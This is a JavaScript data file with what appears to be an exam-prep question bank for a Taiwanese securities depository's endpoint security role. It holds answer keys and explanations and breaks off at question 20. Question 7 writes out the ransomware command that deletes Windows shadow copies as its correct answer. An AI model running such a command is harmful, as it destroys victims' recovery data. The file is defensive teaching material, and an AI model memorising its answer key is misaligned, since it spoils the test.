/**
 * 臺灣集中保管結算所 (TDCC) - 400 題全真題庫資料庫
 * 包含 200 題單選題 + 200 題問答/情境題，100% 不重複
 */
const TDCC_QUIZ_DATA = {
  "meta": {
    "title": "臺灣集中保管結算所 (TDCC) - OA 及端點資安管理人員 (7職等 初級專員) 全真題庫",
    "totalQuestions": 400,
    "mcqCount": 200,
    "essayCount": 200,
    "categories": [
      {
        "id": "sec-mcq",
        "name": "資訊安全概論 - 選擇題",
        "count": 100,
        "type": "mcq",
        "range": "1 - 100"
      },
      {
        "id": "win-mcq",
        "name": "Windows 系統管理與 VMware - 選擇題",
        "count": 100,
        "type": "mcq",
        "range": "101 - 200"
      },
      {
        "id": "sec-essay",
        "name": "資訊安全概論 - 問答/實務情境題",
        "count": 100,
        "type": "essay",
        "range": "201 - 300"
      },
      {
        "id": "win-essay",
        "name": "Windows 系統管理與 VMware - 問答/實務情境題",
        "count": 100,
        "type": "essay",
        "range": "301 - 400"
      }
    ],
    "builtAt": "2026-11-28",
    "author": "TDCC 備考專案組"
  },
  "questions": [
    {
      "id": 1,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (EDR/XDR)",
      "stem": "在端點偵測與回應（EDR）系統中，當端點主機遭受勒索軟體加密行為時，EDR 的「網路隔離（Network Isolation）」功能主要發揮下列何種作用？",
      "options": [
        {
          "label": "A",
          "text": "立即中斷該主機電源以防止硬碟資料繼續遭到破壞"
        },
        {
          "label": "B",
          "text": "阻斷該主機所有對外與內網連線，但維持與 EDR 雲端管理平台的安全通訊以進行調查與鑑識"
        },
        {
          "label": "C",
          "text": "自動格式化感染分區並從備份伺服器即時拉取還原映像檔"
        },
        {
          "label": "D",
          "text": "將該端點從 Active Directory 網域中永久刪除以消除信任關係"
        }
      ],
      "answer": "B",
      "analysis": "EDR 隔離主機時會切斷所有業務與橫向流量，但必須保留與 EDR 控制平台的連線以供資安人員執行遠端調查與鑑識收集。",
      "detailedExplanation": {
        "keyConcept": "EDR 網路隔離 (Network Isolation) 機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "網路隔離是處置受害主機的標準操作，阻斷勒索軟體橫向擴散及 C2 伺服器通訊，但不可拔電源或全面斷網，以免遺失揮發性記憶體證據。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 關機拔電會遺失 RAM 記憶體暫態數位證據。(B) 正確，阻斷業務流量，保留 EDR 遙測與鑑識通道。(C) EDR 非格式化軟體。(D) 隨意刪除電腦帳號會破壞歷史記錄稽核關聯性。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所維運大量 OA 端點，一旦發現疑似勒索活動，第一時間啟動 EDR 隔離可防止衝擊擴散至內部核心系統。"
          }
        ]
      }
    },
    {
      "id": 2,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (EDR/XDR)",
      "stem": "關於 XDR（擴展型偵測及回應，Extended Detection and Response）與傳統 EDR 之主要差異，下列敘述何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "XDR 僅能在行動裝置（iOS/Android）上運作，無法防護 Windows 伺服器"
        },
        {
          "label": "B",
          "text": "XDR 將端點、網路流量、電子郵件、身分識別與雲端工作負載等遙測數據整合關聯分析"
        },
        {
          "label": "C",
          "text": "XDR 完全捨棄了主機端 Agent，純粹依賴網路交換器的 NetFlow 封包進行判斷"
        },
        {
          "label": "D",
          "text": "XDR 僅具備警報告警功能，無法發動任何自動化處置措施"
        }
      ],
      "answer": "B",
      "analysis": "XDR 的核心價值在於跨維度（端點、網路、郵件、身分、雲端）的遙測數據關聯分析，打破傳統單點防護孤島。",
      "detailedExplanation": {
        "keyConcept": "EDR 到 XDR 的架構演進",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "現代複合式威脅常跨越釣魚郵件、憑證竊取與內網橫向滲透。XDR 整合多源數據，提供全局端到端可視性與跨領域自動應變能力。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 錯誤，XDR 支援各類伺服器與端點。(B) 正確，整合多維度遙測關聯分析。(C) 錯誤，XDR 仍重度倚賴主機端 Agent 蒐集行為細節。(D) 錯誤，XDR 支援多種自動化跨平台阻斷劇本。"
          },
          {
            "title": "集保實務連結",
            "content": "金融資安聯防要求建立端點與身分識別、電子郵件的整合能見度，XDR 是達成金管會監控要求之關鍵。"
          }
        ]
      }
    },
    {
      "id": 3,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (應用程式控管)",
      "stem": "在 Windows 企業端點環境中，若欲強制限制使用者僅能執行經資訊部門簽章核可的應用程式，下列哪一項微軟內建安全防護機制最具防護強度？",
      "options": [
        {
          "label": "A",
          "text": "Windows Defender 智慧型螢幕篩選器 (SmartScreen)"
        },
        {
          "label": "B",
          "text": "應用程式控制策略 (Windows Defender Application Control, WDAC)"
        },
        {
          "label": "C",
          "text": "Internet Explorer 增強式安全性設定 (IE ESC)"
        },
        {
          "label": "D",
          "text": "Windows 遠端桌面連線限制原則"
        }
      ],
      "answer": "B",
      "analysis": "WDAC 是基於核心層（Kernel-level）與虛擬化安全性（VBS）的高強度應用程式白名單控管機制，能有效抵禦未經授權程式與無檔案攻擊。",
      "detailedExplanation": {
        "keyConcept": "Windows 應用程式白名單 (WDAC vs AppLocker)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "WDAC 在 Windows 核心層運作，即使攻擊者取得本機系統管理員 (Local Admin) 權限也難以輕易繞過，是微軟推薦防範勒索軟體的最佳實踐。"
          },
          {
            "title": "選項辨析",
            "content": "(A) SmartScreen 依賴雲端信譽評等。(B) 正確，WDAC 提供企業級程式碼完整性策略。(C) IE ESC 僅限制老舊瀏覽器下載。(D) 與應用程式白名單無關。"
          },
          {
            "title": "集保實務連結",
            "content": "金融周邊單位對 OA 主機執行白名單控管，防範行員因釣魚下載未知勒索程式。"
          }
        ]
      }
    },
    {
      "id": 4,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (DLP 與周邊控管)",
      "stem": "為防止內部敏感資料（如投資人集保帳號、身分證號碼）透過 USB 隨身碟未經授權攜出，下列何種管理措施最為合規且具威懾防護力？",
      "options": [
        {
          "label": "A",
          "text": "僅在辦公室牆面張貼資安宣導標語，不進行技術性封鎖"
        },
        {
          "label": "B",
          "text": "透過 GPO 徹底停用外接儲存裝置寫入權限，並部署端點 DLP 進行內容關鍵字稽核與審批機制"
        },
        {
          "label": "C",
          "text": "允許全員自由使用 USB，但每季要求員工主動繳交隨身碟由主管手動檢查"
        },
        {
          "label": "D",
          "text": "將所有電腦的 USB 實體插孔全部灌入快乾膠破壞"
        }
      ],
      "answer": "B",
      "analysis": "兼具技術管控（GPO 限制卸除式存放裝置寫入）與內容感知防護（DLP 偵測個資並留存審批軌跡），符合金管會稽核標準。",
      "detailedExplanation": {
        "keyConcept": "周邊裝置安全管控與端點資料外洩防護 (DLP)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "金融業端點資安要求對外接媒體採取「預設拒絕（Default Deny）」原則，若業務確有需要，須搭配加密特定硬碟或透過 DLP 系統進行敏感內容比對與放行申請。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 缺乏技術防護。(B) 正確，結合 GPO 原則控管與 DLP 深度內容檢查。(C) 人工作業不可靠且無法即時攔阻。(D) 破壞硬體影響滑鼠鍵盤等正常周邊運作。"
          },
          {
            "title": "集保實務連結",
            "content": "臺灣集保結算所處理全國集中保管有價證券資料，端點 USB 嚴格控管與防洩漏是金管會重點檢查項目。"
          }
        ]
      }
    },
    {
      "id": 5,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (EDR/XDR)",
      "stem": "在微軟 Microsoft Defender for Endpoint (MDE) 中，資安維運人員最常使用下列哪一種查詢語言進行進階威脅搜捕（Advanced Hunting）？",
      "options": [
        {
          "label": "A",
          "text": "Kusto Query Language (KQL)"
        },
        {
          "label": "B",
          "text": "Transact-SQL (T-SQL)"
        },
        {
          "label": "C",
          "text": "Structured Query Language (ANSI SQL)"
        },
        {
          "label": "D",
          "text": "GraphQL"
        }
      ],
      "answer": "A",
      "analysis": "KQL (Kusto Query Language) 是 Microsoft Defender XDR、Microsoft Sentinel (SIEM) 與 Azure Monitor 的標準大數據查詢語言。",
      "detailedExplanation": {
        "keyConcept": "Microsoft Defender for Endpoint 進階搜捕語言",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "KQL 專為處理巨量遙測日誌而設計，具有管線運算符 (|)、強大的字串比對與時間序列聚合功能，是資安分析師在 MDE 進行狩獵必備技能。KQL 語法以表格驅動，支援即時過濾數百萬筆端點連線與行程建立事件。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，KQL 是微軟雲端資安體系的查詢核心。(B) T-SQL 用於關聯式資料庫 SQL Server。(C) ANSI SQL 用於傳統關聯資料庫。(D) GraphQL 用於前端 API 查詢。"
          },
          {
            "title": "集保實務連結",
            "content": "OA 資安人員需透過 KQL 語法快速過濾 DeviceProcessEvents 與 DeviceNetworkEvents，定位可疑端點行程。"
          }
        ]
      }
    },
    {
      "id": 6,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (弱點管理)",
      "stem": "端點弱點管理（Vulnerability Management）生命週期中，CVSS v3.1 評分達到多少分以上，通常被定義為「重大（Critical）」等級，企業應優先進行緊急補丁？",
      "options": [
        {
          "label": "A",
          "text": "5.0 ~ 6.9"
        },
        {
          "label": "B",
          "text": "7.0 ~ 8.9"
        },
        {
          "label": "C",
          "text": "9.0 ~ 10.0"
        },
        {
          "label": "D",
          "text": "3.0 ~ 4.9"
        }
      ],
      "answer": "C",
      "analysis": "CVSS v3.1 嚴重度劃分：None (0.0), Low (0.1-3.9), Medium (4.0-6.9), High (7.0-8.9), Critical (9.0-10.0)。",
      "detailedExplanation": {
        "keyConcept": "通用弱點評分系統 (CVSS v3.1) 分級",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "重大 (Critical: 9.0-10.0) 弱點通常具備可遠端免身分驗證執行程式碼 (RCE) 特性，極易遭蠕蟲化利用，金融機構通常規範須於極短時間內完成評估並修補。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 為 Medium。(B) 為 High。(C) 正確，9.0 ~ 10.0 屬 Critical。(D) 為 Low。"
          },
          {
            "title": "集保實務連結",
            "content": "針對 CVSS 9.0+ 漏洞（如 Log4j、Exchange ProxyLogon），集保結算所必須啟動緊急應變程序加速派送修補。"
          }
        ]
      }
    },
    {
      "id": 7,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (惡意程式防護)",
      "stem": "勒索軟體常用哪種 Windows 內建工具或指令來刪除磁碟的磁碟陰影複製（Volume Shadow Copies），以防止被害者透過本機快照還原檔案？",
      "options": [
        {
          "label": "A",
          "text": "vssadmin.exe delete shadows /all /quiet"
        },
        {
          "label": "B",
          "text": "chkdsk.exe /f /r"
        },
        {
          "label": "C",
          "text": "ipconfig.exe /flushdns"
        },
        {
          "label": "D",
          "text": "netstat.exe -ano"
        }
      ],
      "answer": "A",
      "analysis": "攻擊者發動勒索加密前，幾乎必執行 vssadmin delete shadows 或 wmic shadowcopy delete 摧毀本機還原點，EDR 會將此行為列為高危觸發指標。",
      "detailedExplanation": {
        "keyConcept": "勒索軟體破壞陰影複製行為指標 (IoC)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Windows 陰影複製技術允許使用者復原先前版本。勒索軟體為迫使被害人支付贖金，會利用 vssadmin、wbadmin 或 bcdedit 等內建系統指令摧毀還原機制。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，典型的勒索軟體破壞指令。(B) 為磁碟檢查修復指令。(C) 為清除 DNS 快取指令。(D) 為檢視網路連線指令。"
          },
          {
            "title": "集保實務連結",
            "content": "EDR 與 SIEM 應建立專屬告警規則，偵測到任何行程呼叫 vssadmin 刪除陰影複製時立即自動阻斷與隔離。"
          }
        ]
      }
    },
    {
      "id": 8,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (攻擊手法)",
      "stem": "「無檔案惡意程式（Fileless Malware）」通常不將惡意執行檔直接落盤（Drop to Disk），而是寄生於合法系統行程或記憶體中。此種利用系統原有合法工具發動攻擊的技術，在資安領域常稱作什麼？",
      "options": [
        {
          "label": "A",
          "text": "SQL Injection (SQLi)"
        },
        {
          "label": "B",
          "text": "Living off the Land (LOLBins)"
        },
        {
          "label": "C",
          "text": "Cross-Site Scripting (XSS)"
        },
        {
          "label": "D",
          "text": "Buffer Overflow (BoF)"
        }
      ],
      "answer": "B",
      "analysis": "LOLBins (Living off the Land Binaries) 指利用系統自帶合法的二進位工具（如 powershell.exe, mshta.exe, certutil.exe, rundll32.exe）執行惡意行為，逃避傳統特徵防毒。",
      "detailedExplanation": {
        "keyConcept": "LOLBins 與無檔案攻擊特徵",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統特徵碼防毒以硬碟檔案雜湊比對為主，LOLBins 利用作業系統信任的白名單工具在記憶體載入執行碼，大幅降低落盤痕跡。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 為 Web 漏洞。(B) 正確，Living off the Land 是無檔案攻擊的標準手法。(C) 為網頁跨站腳本。(D) 為底層記憶體溢位。"
          },
          {
            "title": "集保實務連結",
            "content": "OA 管理人員應限制或稽核 certutil 下載、mshta 與 PowerShell 非受限腳本執行。"
          }
        ]
      }
    },
    {
      "id": 9,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (瀏覽器與外掛)",
      "stem": "針對同仁日常辦公瀏覽器安全，下列何者屬於防範惡意擴充功能（Extensions）與機密資料遭竊的最佳實踐？",
      "options": [
        {
          "label": "A",
          "text": "開放同仁自由在 Chrome Web Store 安裝各類免費 VPN 與加速器外掛"
        },
        {
          "label": "B",
          "text": "透過 GPO 或 MDM 設定 ExtensionInstallBlocklist 預設全面封鎖，僅以 ExtensionInstallAllowlist 釋出經資安審核之擴充清單"
        },
        {
          "label": "C",
          "text": "要求使用者在公務電腦上只使用無痕模式（Incognito Mode）"
        },
        {
          "label": "D",
          "text": "將所有員工螢幕解析度固定在 800x600 以降低資料外洩風險"
        }
      ],
      "answer": "B",
      "analysis": "利用群組原則（GPO/Intune）強制落實瀏覽器擴充功能白名單，能有效阻斷惡意 Extension 竊取同仁登入 Token 或網頁表單資料。",
      "detailedExplanation": {
        "keyConcept": "企業瀏覽器安全管理策略",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "第三方瀏覽器外掛常具備讀取與變更造訪網站所有資料的過大權限，常成為供應鏈攻擊與憑證竊取的破口。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 嚴重資安隱患。(B) 正確，預設封鎖、白名單放行。(C) 無痕模式僅不保留本機紀錄，無法阻擋惡意外掛監控。(D) 荒謬選項。"
          },
          {
            "title": "集保實務連結",
            "content": "金融周邊單位對端點瀏覽器環境採集中派送設定，嚴禁自行安裝未受控外掛。"
          }
        ]
      }
    },
    {
      "id": 10,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (身分鑑別與憑證)",
      "stem": "在 Windows 端點受到攻擊時，Mimikatz 等工具常透過讀取哪一個系統行程的記憶體空間，藉此傾印（Dump）出明文密碼或 NTLM 雜湊值？",
      "options": [
        {
          "label": "A",
          "text": "explorer.exe"
        },
        {
          "label": "B",
          "text": "lsass.exe (Local Security Authority Subsystem Service)"
        },
        {
          "label": "C",
          "text": "notepad.exe"
        },
        {
          "label": "D",
          "text": "spoolsv.exe"
        }
      ],
      "answer": "B",
      "analysis": "LSASS 負責 Windows 安全性身分驗證與憑證快取，是攻擊者獲取本機管理員權限後最主要的密碼傾印目標。",
      "detailedExplanation": {
        "keyConcept": "LSASS 記憶體保護與 Credential Dumping",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "攻擊者常利用特權呼叫 MiniDumpWriteDump 存取 lsass.exe。微軟提供 LSA Protection (RunAsPPL) 與 Credential Guard 進行硬核防禦。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 為檔案總管。(B) 正確，lsass.exe 是本機安全性授權子系統。(C) 為記事本。(D) 為列印多工緩衝處理常式。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所應在 OA 端點全面啟用 LSA Protection 與 Credential Guard，徹底杜絕憑證竊取攻擊。"
          }
        ]
      }
    },
    {
      "id": 11,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (磁碟加密)",
      "stem": "Windows 企業版提供的 BitLocker 磁碟加密功能，若搭配主機板上的哪一項硬體安全晶片使用，能在不需手動輸入複雜解密金鑰的情況下，於開機時驗證系統開機元件的完整性？",
      "options": [
        {
          "label": "A",
          "text": "TPM (Trusted Platform Module)"
        },
        {
          "label": "B",
          "text": "GPU (Graphics Processing Unit)"
        },
        {
          "label": "C",
          "text": "NIC (Network Interface Card)"
        },
        {
          "label": "D",
          "text": "RAID 控制卡"
        }
      ],
      "answer": "A",
      "analysis": "TPM 晶片透過 PCR（平台組態暫存器）測量開機載入程序完整性，若韌體或開機檔案未遭竄改，方釋放 BitLocker 金鑰。",
      "detailedExplanation": {
        "keyConcept": "BitLocker 與 TPM 安全開機度量機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "TPM 2.0 提供硬體層級的信任根 (Root of Trust)。當筆記型電腦或辦公硬碟失竊時，即便攻擊者將硬碟拔至其他主機也無法解密讀取內容。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，TPM 是微軟安全開機與全磁碟加密的基石。(B) 負責圖形運算。(C) 為網路卡。(D) 為磁碟陣列卡。"
          },
          {
            "title": "集保實務連結",
            "content": "同仁攜出辦公的筆電須全面啟用 BitLocker + TPM 2.0，符合金融個資防外洩標準。"
          }
        ]
      }
    },
    {
      "id": 12,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (補丁管理)",
      "stem": "微軟官方每個月定期發布安全更新的日子（俗稱 Patch Tuesday），通常落在每個月的哪一天？",
      "options": [
        {
          "label": "A",
          "text": "每個月的第一個星期一"
        },
        {
          "label": "B",
          "text": "每個月的第二個星期二 (太平洋時間)"
        },
        {
          "label": "C",
          "text": "每個月的最後一個星期五"
        },
        {
          "label": "D",
          "text": "每個月的 15 號"
        }
      ],
      "answer": "B",
      "analysis": "微軟例行安全更新於每個月第二個星期二（Patch Tuesday）釋出，次日即為台灣時間週三清晨。",
      "detailedExplanation": {
        "keyConcept": "微軟安全補丁發布週期",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "維運與資安人員須在此週期評估安全性更新 (B Release)，在測試環境驗證相容性後，透過 WSUS/Intune 於排定維護窗口派送。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 錯誤。(B) 正確，第二個星期二。(C) 錯誤。(D) 錯誤。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所維運規範要求排定例行補丁時程表，並依此節奏落實 OA 與伺服器版本防護。"
          }
        ]
      }
    },
    {
      "id": 13,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (攻擊防禦)",
      "stem": "在 Windows 10/11 與 Windows Server 2022 中，攻擊表面縮小規則（Attack Surface Reduction, ASR）無法直接防禦下列何種情境？",
      "options": [
        {
          "label": "A",
          "text": "封鎖 Office 應用程式建立子行程 (Child Process)"
        },
        {
          "label": "B",
          "text": "封鎖未簽章與可疑的腳本從郵件或網頁下載後直接執行"
        },
        {
          "label": "C",
          "text": "防止偷取 Windows 本機安全性授權子系統 (lsass.exe) 的憑證"
        },
        {
          "label": "D",
          "text": "完全阻止實體機房發生火災或地震等天然災害造成的伺服器損毀"
        }
      ],
      "answer": "D",
      "analysis": "ASR 是軟體端點加固規則，防範惡意行為向量；天然災害必須由實體安全控制措施與災難復原中心 (DR) 承擔。",
      "detailedExplanation": {
        "keyConcept": "微軟攻擊表面縮小規則 (ASR)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "ASR 規則是 Defender Antivirus/MDE 的強大功能，例如封鎖 Office 衍生 cmd.exe、封鎖可執行檔呼叫 WMI 等，能阻斷絕大多數巨集與惡意軟體入口。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(C) 均為微軟標準 ASR 規則防護範疇。(D) 屬於實體安全與 BCP/DR 範疇。"
          },
          {
            "title": "集保實務連結",
            "content": "在 OA 環境啟用 ASR 規則，能有效在巨集攻擊發生瞬間予以攔截。"
          }
        ]
      }
    },
    {
      "id": 14,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (合規基準)",
      "stem": "針對 Windows 作業系統與端點應用的安全加固，國際上被最廣泛採納作為設定基準（Baseline）且被金融機構普遍引用的權威標準為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "CIS Benchmarks (Center for Internet Security)"
        },
        {
          "label": "B",
          "text": "W3C HTML5 Standard"
        },
        {
          "label": "C",
          "text": "IEEE 802.3 乙太網路標準"
        },
        {
          "label": "D",
          "text": "PCI SSC 軟體開發語言手冊"
        }
      ],
      "answer": "A",
      "analysis": "CIS Benchmarks 是國際公認的系統加固指引，各國金融業與資通安全管理法 A 級機關普遍依據其 Level 1 / Level 2 建立 GPO 安全基線。",
      "detailedExplanation": {
        "keyConcept": "CIS 安全基準與系統加固",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "CIS 針對 Windows Server、Windows 10/11、Active Directory、VMware 等均提供嚴格的數百項配置檢核項，是系統弱點掃描工具與內部稽核的重要依據。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，CIS Benchmarks 是權威系統加固標準。(B) 為網頁標記語言標準。(C) 為網路硬體連線標準。(D) 無此具體標準。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的 Windows 伺服器與端點映像檔 (Golden Image) 須參考 CIS Benchmark 進行 GPO 加固。"
          }
        ]
      }
    },
    {
      "id": 15,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (防毒與即時防護)",
      "stem": "現代次世代防毒（NGAV, Next-Generation Antivirus）與傳統防毒軟體相比，其最顯著的升級特色為何？",
      "options": [
        {
          "label": "A",
          "text": "全面放棄記憶體掃描，僅在電腦關機前才進行一次性硬碟比對"
        },
        {
          "label": "B",
          "text": "採用機器學習、行為啟發式分析（Heuristics）與雲端動態沙箱，具備零日威脅偵測能力"
        },
        {
          "label": "C",
          "text": "只能依賴防毒公司每週寄送的實體光碟更新病毒碼檔案"
        },
        {
          "label": "D",
          "text": "只能安裝在 Linux 系統，Windows 環境完全不適用"
        }
      ],
      "answer": "B",
      "analysis": "NGAV 超越靜態簽章特徵碼，利用行為分析、機器學習與微軟智能安全圖譜（Intelligent Security Graph）阻斷未知與變種威脅。",
      "detailedExplanation": {
        "keyConcept": "次世代防毒 (NGAV) 的核心技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統防毒對變形勒索病毒或新編譯惡意程式 (Zero-day) 往往存在偵測時間差。NGAV 透過行為監控，即使病毒碼未更新，只要行程出現異常行為即立刻阻斷。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(C)(D) 皆違背現代資安常識。(B) 正確描述機器學習與行為監控特性。"
          },
          {
            "title": "集保實務連結",
            "content": "OA 端點安裝 Defender for Endpoint 等 NGAV 引擎，能即時防禦變種勒索病毒。"
          }
        ]
      }
    },
    {
      "id": 16,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (網路存取控制)",
      "stem": "企業在端點實施 802.1X 網路存取控制（NAC）時，若個人電腦欲連接內部辦公有線網路，通常透過哪一個協定由 RADIUS 伺服器向 Active Directory 進行憑證或身分驗證？",
      "options": [
        {
          "label": "A",
          "text": "EAP-TLS 或 PEAP (Extensible Authentication Protocol)"
        },
        {
          "label": "B",
          "text": "Telnet"
        },
        {
          "label": "C",
          "text": "SNMPv1"
        },
        {
          "label": "D",
          "text": "TFTP"
        }
      ],
      "answer": "A",
      "analysis": "802.1X 使用 EAP（可延伸驗證通訊協定），其中 EAP-TLS（基於電腦數位憑證）被視為最安全的雙向身分驗證方式。",
      "detailedExplanation": {
        "keyConcept": "802.1X NAC 與 EAP-TLS 網路安全認證",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "未通過 802.1X 認證的設備會被交換器劃分至隔離 VLAN (Guest/Remediation)，防止外來筆電隨意接入內網竊取資料。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，EAP-TLS/PEAP 是標準 802.1X 驗證通訊協定。(B)(C)(D) 均為明文不安全協定。"
          },
          {
            "title": "集保實務連結",
            "content": "集保辦公網實體埠全面啟用 802.1X，確保只有派發企業憑證的合格 OA 電腦可存取金融網絡。"
          }
        ]
      }
    },
    {
      "id": 17,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (應用程式控制)",
      "stem": "在設定 Windows AppLocker 原則時，下列哪一種規則條件在維運管理上彈性最高，且不會因軟體版本小幅更新修補而導致規則失效？",
      "options": [
        {
          "label": "A",
          "text": "檔案雜湊 (File Hash) 規則"
        },
        {
          "label": "B",
          "text": "發行者 (Publisher / Digital Signature) 規則"
        },
        {
          "label": "C",
          "text": "檔案大小 (File Size) 規則"
        },
        {
          "label": "D",
          "text": "建立日期 (Creation Date) 規則"
        }
      ],
      "answer": "B",
      "analysis": "發行者規則依賴軟體的數位簽章（如 Microsoft Corporation），即使版本號升級，只要簽章有效即維持信任，大幅降低維護成本；Hash 規則在檔案每次更新後雜湊值均會變動。",
      "detailedExplanation": {
        "keyConcept": "AppLocker 規則類型評估",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "AppLocker 提供三種主要規則：路徑 (Path)、檔案雜湊 (Hash) 與發行者 (Publisher)。路徑易被繞過，Hash 缺乏更新彈性，發行者兼顧安全與可維護性。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 檔案每次更新雜湊值即改變。(B) 正確，發行者簽章兼顧安全性與升級平滑性。(C)(D) AppLocker 不支援純大小或日期單獨規則。"
          },
          {
            "title": "集保實務連結",
            "content": "集保內部核可軟體統一要求發行商數位簽章，維運人員以發行者規則快速建立受信任軟體池。"
          }
        ]
      }
    },
    {
      "id": 18,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (日誌與監控)",
      "stem": "微軟官方推薦用於擴展 Windows 端點進階事件稽核的免費微軟工具，能詳細記錄行程建立、網路連線、檔案時間戳竄改等細緻日誌的是哪一個工具？",
      "options": [
        {
          "label": "A",
          "text": "Sysmon (System Monitor, Sysinternals 工具集)"
        },
        {
          "label": "B",
          "text": "Paint.exe (小畫家)"
        },
        {
          "label": "C",
          "text": "Solitaire.exe (接龍)"
        },
        {
          "label": "D",
          "text": "DirectX 診斷工具"
        }
      ],
      "answer": "A",
      "analysis": "Sysmon (System Monitor) 深度掛鉤 Windows 核心驅動程式，將詳細的行程鏈（Event ID 1）、網路連線（Event ID 3）與驅動程式載入（Event ID 6）寫入日誌。",
      "detailedExplanation": {
        "keyConcept": "Sysmon 在端點資安可視性的重要地位",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Windows 原生 Event ID 4688 缺乏雜湊值與完整指令列細節，Sysmon 搭配 SwiftOnSecurity 開源設定檔是建立 SOC 監控的重要端點日誌補充。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Sysmon 是資安界公認必備的進階日誌工具。(B)(C)(D) 與資安日誌無關。"
          },
          {
            "title": "集保實務連結",
            "content": "在重要 Windows 主機部署 Sysmon，可將關鍵活動回傳 SIEM，強化威脅偵測。"
          }
        ]
      }
    },
    {
      "id": 19,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (虛擬化與沙箱)",
      "stem": "使用者若需要開啟外部客戶寄送之不可信或可疑 PDF/Office 附件，在不安裝第三方軟體的情況下，Windows 10/11 專業版與企業版內建的哪一項隔離沙箱技術能提供拋棄式（Disposable）的安全環境？",
      "options": [
        {
          "label": "A",
          "text": "Windows Sandbox (Windows 沙箱)"
        },
        {
          "label": "B",
          "text": "Windows Media Player"
        },
        {
          "label": "C",
          "text": "遠端桌面助理"
        },
        {
          "label": "D",
          "text": "工作排程器"
        }
      ],
      "answer": "A",
      "analysis": "Windows Sandbox 基於 Hyper-V 硬體隔離技術，提供乾淨獨立且用完即毀的輕量虛擬環境，關閉時內部所有變更與檔案立即徹底清除。",
      "detailedExplanation": {
        "keyConcept": "Windows Sandbox 運作機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Windows Sandbox 共享主機作業系統映像，但透過虛擬化容器隔離，即便在沙箱內執行惡意軟體也不會感染實體宿主機。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Windows Sandbox 提供原生的拋棄式隔離環境。(B) 為影音播放器。(C) 為遠端協助工具。(D) 為排程工具。"
          },
          {
            "title": "集保實務連結",
            "content": "資安專員在初步檢視可疑釣魚郵件樣本時，可先利用 Windows Sandbox 隔離執行。"
          }
        ]
      }
    },
    {
      "id": 20,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (資產與管理)",
      "stem": "針對大量 Windows OA 筆電與桌機的跨互聯網集中安全策略配置與遠端抹除，微軟雲端端點管理解決方案主要依託下列哪一項平台？",
      "options": [
        {
          "label": "A",
          "text": "Microsoft Intune (端點管理員)"
        },
        {
          "label": "B",
          "text": "Microsoft Access 2003"
        },
        {
          "label": "C",
          "text": "Windows Movie Maker"
        },
        {
